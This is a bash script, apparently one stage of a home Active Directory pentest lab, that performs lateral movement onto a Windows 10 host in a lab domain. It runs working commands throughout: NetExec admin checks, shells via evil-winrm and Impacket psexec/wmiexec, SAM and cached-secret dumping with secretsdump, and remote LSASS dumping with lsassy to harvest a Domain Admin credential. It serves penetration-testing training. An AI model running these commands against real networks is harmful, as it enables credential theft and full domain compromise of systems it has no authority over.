#!/usr/bin/env bash
# ============================================================================
# Stage 6 (Optional - requires WIN10 built): Lateral Movement
# helpdesk01 is local admin on WIN10 (but NOT domain-wide). WIN10 also has a
# scheduled task that logs svc_backup in nightly (see
# scripts/win10-setup/simulate-admin-task.ps1) - so, unlike a dead-end local
# admin finding, this path ends in recovering svc_backup's (Domain Admin)
# credentials directly from LSASS. This is an INDEPENDENT second route to
# DA alongside the ACL-abuse path in Stage 5 - run this one even if you've
# already compromised svc_backup via ACL abuse, and document both in your
# report as separate findings with separate root causes.
# ============================================================================
set -euo pipefail

WIN10_IP="10.10.10.20"
DOMAIN="goadlite.local"
USER="helpdesk01"
read -r -s -p "Enter helpdesk01 password: " PASS; echo

echo "[*] Confirming local admin access on WIN10 via NetExec..."
nxc smb "$WIN10_IP" -u "$USER" -p "$PASS" -d "$DOMAIN"
# Look for (Pwn3d!) in the output - that's NetExec's marker for confirmed admin.

echo "[*] Option A - Interactive shell via evil-winrm (if WinRM is enabled)..."
evil-winrm -i "$WIN10_IP" -u "$USER" -p "$PASS"

echo "[*] Option B - PsExec-style shell via Impacket..."
psexec.py "${DOMAIN}/${USER}:${PASS}@${WIN10_IP}"

echo "[*] Option C - WMI-based execution (quieter, no service binary dropped)..."
wmiexec.py "${DOMAIN}/${USER}:${PASS}@${WIN10_IP}"

echo "[*] Dumping local SAM + cached domain secrets via Impacket (remote, no binary dropped)..."
secretsdump.py "${DOMAIN}/${USER}:${PASS}@${WIN10_IP}"

echo "[*] If the scheduled task (simulate-admin-task.ps1) has run at least once, svc_backup's"
echo "    credential material will be in LSASS. Dump it remotely with NetExec's lsassy module"
echo "    (no need to manually run Mimikatz interactively):"
nxc smb "$WIN10_IP" -u "$USER" -p "$PASS" -d "$DOMAIN" -M lsassy

echo "[*] Alternative if lsassy isn't available: trigger the task now, then dump LSASS directly."
echo "    From an evil-winrm/psexec shell on WIN10:"
echo '    schtasks /Run /TN "Nightly Backup Status Check"'
echo '    # then, from the attacker box:'
echo "    nxc smb ${WIN10_IP} -u ${USER} -p '${PASS}' -d ${DOMAIN} -M lsassy"

echo "[+] Expected result: svc_backup's NTLM hash/credential recovered from WIN10's memory -"
echo "    a Domain Admin credential obtained via lateral movement + credential harvesting,"
echo "    entirely independent of the ACL-abuse path in Stage 5. Use it directly in Stage 7."
